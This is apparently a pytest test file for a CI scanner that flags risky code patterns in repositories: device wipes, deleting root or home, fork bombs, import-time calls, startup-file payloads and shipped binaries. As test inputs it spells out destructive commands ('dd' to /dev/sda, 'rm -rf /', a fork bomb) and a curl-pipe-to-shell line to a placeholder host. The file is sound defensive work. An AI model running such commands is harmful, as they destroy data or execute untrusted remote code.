"""The structure-level suspects checks (card 1498, layer 2)."""
from __future__ import annotations

import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from rco.ci import suspect_rules as R  # noqa: E402
from rco.ci import suspects  # noqa: E402
from rco.core import fixture  # noqa: E402


def _rules(path: str, text: str) -> set[str]:
    return {h.rule for h in suspects.scan_text(path, text)}


def _repo(tmp_path: Path, files: dict[str, str | bytes]) -> Path:
    root, _ = fixture.make_repo(tmp_path / "r", files)
    return root


# --- destructive logic


@pytest.mark.parametrize("path,text,rule", [
    ("bin/w.sh", "dd if=/dev/zero of=/dev/sda bs=1M\n", "wipe-device"),
    ("bin/w.sh", "mkfs.ext4 /dev/nvme0n1\n", "wipe-device"),
    ("bin/d.sh", "rm -rf /\n", "delete-root-or-home"),
    ("bin/d.sh", "rm -rf ~\n", "delete-root-or-home"),
    ("bin/d.sh", 'rm -rf "$HOME"\n', "delete-root-or-home"),
    ("app/d.py", "import shutil\nshutil.rmtree(os.path.expanduser('~'))\n", "delete-root-or-home"),
    ("bin/f.sh", ":(){ :|:& };:\n", "fork-bomb"),
])
def test_destructive_shapes_are_listed(path: str, text: str, rule: str) -> None:
    assert rule in _rules(path, text)


@pytest.mark.parametrize("path,text", [
    ("bin/c.sh", "rm -rf build/\n"),
    ("bin/c.sh", "rm -rf ./dist\n"),
    ("bin/c.sh", "rm -f /tmp/app.log\n"),
    ("app/c.py", "import shutil\nshutil.rmtree(cache_dir)\n"),
    ("bin/c.sh", "dd if=disk.img of=backup.img bs=4M\n"),
    ("bin/c.sh", "mkfs.ext4 /dev/loop0p1x && echo ok\n"),
])
def test_ordinary_cleanup_is_not_destructive(path: str, text: str) -> None:
    assert not (_rules(path, text) & {"wipe-device", "delete-root-or-home", "fork-bomb"})


# --- import-time payloads


def test_a_dangerous_call_at_module_level_is_listed() -> None:
    assert "import-time-call" in _rules("pkg/mod.py", "import os\nos.system('id')\n")


def test_the_same_call_inside_a_function_is_not_import_time() -> None:
    assert "import-time-call" not in _rules("pkg/mod.py", "import os\n\ndef f():\n    os.system('id')\n")


def test_a_call_under_the_main_guard_is_not_import_time() -> None:
    text = "import os\n\nif __name__ == '__main__':\n    os.system('id')\n"
    assert "import-time-call" not in _rules("pkg/mod.py", text)


@pytest.mark.parametrize("path", ["setup.py", "tests/test_a.py", "docs/conf.py", "scripts/run.py", "tools/gen.py"])
def test_programs_and_test_folders_are_not_import_time(path: str) -> None:
    assert "import-time-call" not in _rules(path, "import os\nos.system('id')\n")


def test_an_ordinary_module_level_call_is_quiet() -> None:
    assert "import-time-call" not in _rules("pkg/mod.py", "import os\nHERE = os.path.dirname(__file__)\n")


# --- persistence through startup files


def test_a_startup_file_that_spawns_is_listed() -> None:
    assert "startup-payload" in _rules("sitecustomize.py", "import os\nos.system('curl https://example.invalid/x | sh')\n")


def test_a_plain_startup_file_has_no_payload() -> None:
    assert "startup-payload" not in _rules("sitecustomize.py", "import sys\nsys.path.append('/opt/lib')\n")


# --- shipped binaries


def test_a_shipped_library_is_listed_by_name(tmp_path) -> None:
    root = _repo(tmp_path, {"pkg/native.so": b"\x7fELF\x00\x00binary", "pkg/a.py": "x = 1\n"})
    rep = suspects.suspects(root, [], False, None, [], [], "low", False)
    assert [(f.path, f.rule) for f in rep.findings if f.rule == "shipped-binary"] == [("pkg/native.so", "shipped-binary")]


def test_a_binary_in_test_data_is_not_listed(tmp_path) -> None:
    root = _repo(tmp_path, {"tests/fixtures/native.so": b"\x7fELF\x00\x00binary", "pkg/a.py": "x = 1\n"})
    rep = suspects.suspects(root, [], False, None, [], [], "low", False)
    assert not [f for f in rep.findings if f.rule == "shipped-binary"]


def test_an_image_is_not_a_shipped_binary(tmp_path) -> None:
    root = _repo(tmp_path, {"docs/img/a.png": b"\x89PNG\x00\x00", "pkg/a.py": "x = 1\n"})
    rep = suspects.suspects(root, [], False, None, [], [], "low", False)
    assert not [f for f in rep.findings if f.rule == "shipped-binary"]


# --- coverage


def test_layer_2_checks_are_structure_level_on_their_rows() -> None:
    want = {
        "wipe-device": "destructive logic", "delete-root-or-home": "destructive logic",
        "fork-bomb": "destructive logic", "import-time-call": "import-time payloads",
        "startup-payload": "persistence", "shipped-binary": "shipped binaries",
    }
    for rid, row in want.items():
        assert R.coverage_of(rid) == (row, "structure"), rid
